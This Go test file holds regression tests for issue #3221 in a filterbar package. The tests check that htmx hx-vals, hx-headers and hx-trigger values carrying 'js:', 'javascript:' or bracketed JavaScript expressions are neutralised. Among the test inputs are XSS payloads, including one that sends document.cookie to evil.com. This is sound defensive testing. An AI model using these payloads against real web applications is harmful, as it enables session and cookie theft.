package filterbar_test

// filterbar_htmx_value_xss_3221_test.go — regression guards for issue #3221
// in the filterbar package.
//
// VULNERABILITY: hx-vals / hx-headers with a "js:" prefix and hx-trigger with
// a "[jsFilter]" expression are evaluated as JavaScript by htmx when they
// appear in the FilterBarOpts.Attrs map. The NAME-based safeAttrName gate
// passes these attribute names; the danger is VALUE-side.
//
// REMEDIATION: filterbar.writeExtraAttrs now calls sanitiseHTMXJSValSinkValue
// and sanitiseHTMXTriggerValue before emitting these attributes.
//
// NEGATIVE-CONTROL: tests FAIL on pre-fix code (no value-side check) and PASS
// with the fix. Must never be deleted or weakened.

import (
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/view"
	"github.com/inxpired/hexago-runtime/view/filterbar"
)

// filterBarHTML renders a FilterBar with the supplied Attrs and returns the
// raw HTML from the RawHTML node.
func filterBarHTML(t *testing.T, attrs map[string]string) string {
	t.Helper()
	n := filterbar.FilterBar(filterbar.FilterBarOpts{
		Action: "/search",
		Attrs:  attrs,
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText},
		},
	})
	rh, ok := n.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar returned unexpected node type %T", n)
	}
	return rh.HTML
}

// =============================================================================
// hx-vals "js:" prefix neutralised
// =============================================================================

// TestFilterBarHxValsJSPrefixNeutralised is the NEGATIVE-CONTROL regression
// test: a "js:..."-prefixed value in FilterBarOpts.Attrs["hx-vals"] must be
// neutralised to "{}" — not rendered verbatim (issue #3221).
func TestFilterBarHxValsJSPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals js: prefix", "hx-vals", "js:{myVal: computeVal()}"},
		{"hx-vals JS: uppercase", "hx-vals", "JS:{myVal: computeVal()}"},
		{"hx-vals with leading space", "hx-vals", "  js:{myVal: computeVal()}"},
		{"hx-headers js: prefix", "hx-headers", `js:{"X-My-Header": getHeader()}`},
		{"HX-VALS uppercase attr name", "HX-VALS", "js:{myVal: computeVal()}"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{tc.attrKey: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:{") {
				t.Errorf("filterbar: hx-vals/hx-headers js: prefix survived for case %q (issue #3221);\n got: %s",
					tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("filterbar: hx-vals/hx-headers value not neutralised to {} for case %q;\n got: %s",
					tc.name, got)
			}
		})
	}
}

// TestFilterBarHxValsPlainJSONPassthrough is the POSITIVE CONTROL: plain JSON
// values in hx-vals / hx-headers must pass through unchanged.
func TestFilterBarHxValsPlainJSONPassthrough(t *testing.T) {
	cases := []struct {
		key string
		val string
	}{
		{"hx-vals", `{"myVal": "hello"}`},
		{"hx-headers", `{"X-My-Header": "value"}`},
		{"hx-vals", `{}`},
	}
	for _, tc := range cases {
		t.Run(tc.key+"/"+tc.val, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{tc.key: tc.val})
			if !strings.Contains(got, tc.key+"=") {
				t.Errorf("filterbar: %q attr was unexpectedly dropped; got: %s", tc.key, got)
			}
		})
	}
}

// =============================================================================
// hx-trigger "[jsFilter]" stripped
// =============================================================================

// TestFilterBarHxTriggerBracketedFilterStripped is the NEGATIVE-CONTROL
// regression test: a "[jsExpr]" filter in an hx-trigger value must be
// stripped from FilterBarOpts.Attrs["hx-trigger"] output (issue #3221).
func TestFilterBarHxTriggerBracketedFilterStripped(t *testing.T) {
	cases := []struct {
		name         string
		attrKey      string
		val          string
		wantStripped string
		wantKept     string
	}{
		{
			name:         "click with shiftKey filter",
			attrKey:      "hx-trigger",
			val:          "click[event.shiftKey]",
			wantStripped: "[event.shiftKey]",
			wantKept:     "click",
		},
		{
			name:         "submit with attacker JS",
			attrKey:      "hx-trigger",
			val:          "submit[fetch('https://evil.com/?c='+document.cookie)]",
			wantStripped: "[fetch(",
			wantKept:     "submit",
		},
		{
			name:         "HX-TRIGGER uppercase attr",
			attrKey:      "HX-TRIGGER",
			val:          "click[jsExpr()]",
			wantStripped: "[jsExpr()]",
			wantKept:     "click",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{tc.attrKey: tc.val})
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("filterbar: hx-trigger bracket filter %q survived (issue #3221);\n got: %s",
					tc.wantStripped, got)
			}
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("filterbar: hx-trigger event name %q was unexpectedly stripped;\n got: %s",
					tc.wantKept, got)
			}
		})
	}
}

// TestFilterBarHxTriggerPlainEventPassthrough is the POSITIVE CONTROL: plain
// hx-trigger values without bracket filters pass through unchanged.
func TestFilterBarHxTriggerPlainEventPassthrough(t *testing.T) {
	cases := []struct {
		val  string
		want string
	}{
		{"click", `hx-trigger="click"`},
		{"submit", `hx-trigger="submit"`},
		{"click once", `hx-trigger="click once"`},
		{"keyup changed delay:500ms", `hx-trigger="keyup changed delay:500ms"`},
	}
	for _, tc := range cases {
		t.Run(tc.val, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{"hx-trigger": tc.val})
			if !strings.Contains(got, tc.want) {
				t.Errorf("filterbar: hx-trigger plain event mangled; want %q;\n got: %s",
					tc.want, got)
			}
		})
	}
}

// =============================================================================
// #3221 gap (adversarial verify 2026-06-25): javascript: bypass +
// comma-in-filter mangle — filterbar copy
// =============================================================================

// TestFilterBarHxValsJavascriptPrefixNeutralised is the NEGATIVE-CONTROL test
// for the "javascript:" bypass in filterbar's hx-vals / hx-headers handling
// (issue #3221 gap). FAILS on pre-fix code; PASSES with the fix.
func TestFilterBarHxValsJavascriptPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals javascript: plain", "hx-vals", "javascript:alert(document.cookie)"},
		{"hx-vals JAVASCRIPT: upper", "hx-vals", "JAVASCRIPT:alert(1)"},
		{"hx-vals Javascript: mixed", "hx-vals", "Javascript:alert(1)"},
		{"hx-vals leading space javascript:", "hx-vals", "  javascript:alert(1)"},
		{"hx-headers javascript: plain", "hx-headers", "javascript:alert(document.cookie)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{tc.attrKey: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "javascript:") {
				t.Errorf("filterbar: javascript: prefix survived in output for case %q "+
					"(issue #3221 javascript: bypass);\n got: %s", tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("filterbar: value not neutralised to {} for case %q;\n got: %s",
					tc.name, got)
			}
		})
	}
}

// TestFilterBarHxTriggerCommaInFilterNotSplit is the NEGATIVE-CONTROL test for
// the comma-in-filter mangle in filterbar (issue #3221 gap). FAILS on pre-fix
// code; PASSES with the bracket-aware split.
func TestFilterBarHxTriggerCommaInFilterNotSplit(t *testing.T) {
	cases := []struct {
		name         string
		val          string
		wantStripped string
		wantKept     string
	}{
		{
			name:         "comma inside filter quotes",
			val:          "submit[fn('a,b')]",
			wantStripped: "b')",
			wantKept:     "submit",
		},
		{
			name:         "comma inside filter no quotes",
			val:          "submit[fn(a,b)]",
			wantStripped: "b)]",
			wantKept:     "submit",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarHTML(t, map[string]string{"hx-trigger": tc.val})
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("filterbar: comma-in-filter produced stray %q "+
					"(issue #3221 bracket-split mangle) for case %q;\n got: %s",
					tc.wantStripped, tc.name, got)
			}
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("filterbar: event name %q was unexpectedly stripped for case %q;\n got: %s",
					tc.wantKept, tc.name, got)
			}
		})
	}
}
